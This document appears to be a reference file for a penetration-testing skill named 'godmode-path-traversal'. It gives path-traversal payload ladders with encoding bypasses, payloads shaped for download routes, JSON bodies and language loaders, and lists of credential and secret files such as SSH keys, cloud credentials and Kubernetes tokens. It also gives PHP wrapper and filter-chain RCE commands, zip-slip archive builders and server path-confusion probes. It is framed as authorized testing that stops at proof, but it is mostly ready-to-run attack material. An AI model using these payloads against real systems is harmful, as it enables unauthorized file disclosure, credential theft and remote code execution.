# Path Traversal Arsenal — `godmode-path-traversal`

Ladders and file lists for `SKILL.md`. Authorized testing only. Benign targets first; stop at proof.

---

## 1. Traversal ladder (save as `traversal-ladder.txt` for ffuf)

```text
../../../../../../etc/hostname
../../../../../../../../../../etc/hostname
/etc/hostname
....//....//....//....//....//etc/hostname
..././..././..././..././etc/hostname
....\/....\/....\/etc/hostname
..%2f..%2f..%2f..%2f..%2fetc%2fhostname
%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fhostname
%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/hostname
..%252f..%252f..%252f..%252fetc%252fhostname
%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fhostname
..%c0%af..%c0%af..%c0%af..%c0%afetc%c0%afhostname
..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc%ef%bc%8fhostname
/var/www/html/../../../../etc/hostname
../../../../etc/hostname%00
../../../../etc/hostname%00.png
../../../../etc/hostname#.png
../../../../etc/hostname?.png
..\..\..\..\..\..\windows\win.ini
..%5c..%5c..%5c..%5cwindows%5cwin.ini
C:\Windows\win.ini
C:/Windows/win.ini
\\?\C:\Windows\win.ini
..／..／..／..／windows／win.ini
..¥..¥..¥..¥windows¥win.ini
```

Notes: `%c0%af` is an overlong UTF-8 `/` (historic IIS/Tomcat bugs; modern decoders reject it); `%ef%bc%8f` is fullwidth `／` (U+FF0F), which NFKC normalization or Windows Best-Fit turn into `/`; `%00` only matters on very old runtimes (PHP before 5.3.4) and in some non-PHP native bindings.

## 2. Sink-shaped payloads

```text
# segment-based download routes
/download/..%2f..%2f..%2f..%2fetc%2fhostname
/files/%2e%2e/%2e%2e/%2e%2e/etc/hostname
/static/..%5c..%5c..%5cwindows%5cwin.ini
# JSON bodies
{"file":"../../../../etc/hostname"}
{"template":"../../../../etc/hostname"}
{"path":["..","..","..","etc","hostname"]}         (servers that join arrays)
# language / theme loaders that append an extension
?lang=../../../../etc/hostname%00          ?lang=../../../../proc/self/cmdline%23
?lang=php://filter/convert.base64-encode/resource=../config     (extension appended by include: .php)
# multipart filename (upload-side traversal, see godmode-file-upload)
filename="../../gm_canary.txt"     filename="..%2f..%2fgm_canary.txt"
```

## 3. High-value files

```text
# Linux / containers
/etc/hostname  /etc/passwd  /etc/hosts  /etc/os-release  /proc/version
/proc/self/environ  /proc/self/cmdline  /proc/self/status  /proc/self/cwd/<file>  /proc/self/fd/<n>
/proc/self/mounts  /run/secrets/<name>  /var/run/secrets/kubernetes.io/serviceaccount/token
/home/<user>/.ssh/id_rsa  /home/<user>/.aws/credentials  /root/.bash_history
# app config (relative to the app root or via /proc/self/cwd)
.env  config/database.yml  config/master.key  config/secrets.yml  application.properties  application.yml
settings.py  local_settings.py  wp-config.php  configuration.php  app/etc/env.php  web.config  appsettings.json
# web servers
/etc/nginx/nginx.conf  /etc/nginx/sites-enabled/default  /etc/apache2/apache2.conf  /etc/apache2/sites-enabled/000-default.conf
/var/log/nginx/access.log  /var/log/apache2/access.log  /usr/local/etc/php/php.ini
# Werkzeug debugger PIN inputs (if /console is exposed)
/etc/machine-id  /proc/sys/kernel/random/boot_id  /proc/self/cgroup  /sys/class/net/eth0/address
# Windows
C:\Windows\win.ini  C:\Windows\System32\drivers\etc\hosts  C:\inetpub\wwwroot\web.config
C:\Windows\System32\inetsrv\config\applicationHost.config  C:\Windows\Panther\Unattend.xml
C:\ProgramData\<app>\appsettings.json
```

Treat Kubernetes service-account tokens and cloud credentials as secrets: show the file is readable (first bytes, redacted) and stop.

## 4. PHP wrapper variants

```text
php://filter/convert.base64-encode/resource=index.php
php://filter/read=convert.base64-encode/resource=index.php
php://filter/convert.base64-encode|convert.base64-encode/resource=index.php
php://filter/string.rot13/resource=index.php
php://filter/convert.iconv.utf-8.utf-16le/resource=index.php
pHp://FilTer/convert.base64-encode/resource=index.php          (case-insensitive scheme)
php://filter/resource=index.php                                 (no filter: plain read)
php://input        (POST body as file; include needs allow_url_include=On)
data:text/plain,<?php echo 7*7; ?>       (allow_url_include=On)
zip://path/to/upload.zip%23inner.php   compress.zlib://index.php   glob://*.php (listing via DirectoryIterator)
```

## 5. Filter chain tooling (exact CLI)

```bash
# arbitrary content -> RCE through include/require
python3 php_filter_chain_generator.py --chain '<?php echo 7*7; ?>  '
python3 php_filter_chain_generator.py --rawbase64 'cwwwwc'           # debug a base64 target
# blind read through read sinks (error oracle)
python3 filters_chain_oracle_exploit.py --target https://t/endpoint --file /etc/hostname --parameter file \
  --verb POST --data '{"other":"value"}' --headers '{"Cookie":"session=..."}' --proxy http://127.0.0.1:8080
# lightyear: implement Remote.oracle() for the target, then
./lightyear.py test
./lightyear.py -c /etc/hostname
# wrapwrap: make the parser echo the file inside a JSON message field
./wrapwrap.py /etc/hostname '{"message":"' '"}' 1000
```

## 6. Archive test cases (canary only)

```python
import zipfile, tarfile, io, os
# 1. dot-dot entry
with zipfile.ZipFile("t1.zip","w") as z: z.writestr("../../gm_canary_t1.txt","gm")
# 2. absolute entry
with zipfile.ZipFile("t2.zip","w") as z: z.writestr("/tmp/gm_canary_t2.txt","gm")
# 3. backslash entry (Windows extractors)
with zipfile.ZipFile("t3.zip","w") as z: z.writestr("..\\..\\gm_canary_t3.txt","gm")
# 4. symlink then write-through (tar)
with tarfile.open("t4.tar","w") as t:
    s = tarfile.TarInfo("lnk"); s.type = tarfile.SYMTYPE; s.linkname = "/tmp"; t.addfile(s)
    f = tarfile.TarInfo("lnk/gm_canary_t4.txt"); data=b"gm"; f.size=len(data); t.addfile(f, io.BytesIO(data))
```

ZIP symlink entries (the CVE-2025-3445 class) store the link target as file data with Unix mode `0o120777` in `external_attr`; build them with `zipfile.ZipInfo` and `info.external_attr = 0o120777 << 16`.

## 7. Server path confusion probes

```text
# nginx alias / proxy_pass off-by-slash (location without trailing slash)
/static../                 /static../nginx.conf          /assets../           /api../server-status
# Tomcat / Jetty behind a proxy
/public/..;/manager/html   /app/..;/actuator/env   /;/admin   /admin;foo=bar/   /..;/WEB-INF/web.xml
# Apache mod_rewrite filename truncation (pre-2.4.60), adapt to the RewriteRule in use
/user/orange%2Fsecret.yml%3F     /upload/1.gif%3fooo.php     /admin.php%3Fooo.php
# Apache DocumentRoot confusion (Debian/Ubuntu /usr/share allowed by default)
/html/usr/share/<app>/<file>%3F
# IIS
/admin/..%5c..%5cweb.config     /~1/   (8.3 short-name probes; see IIS short-name scanners)
```
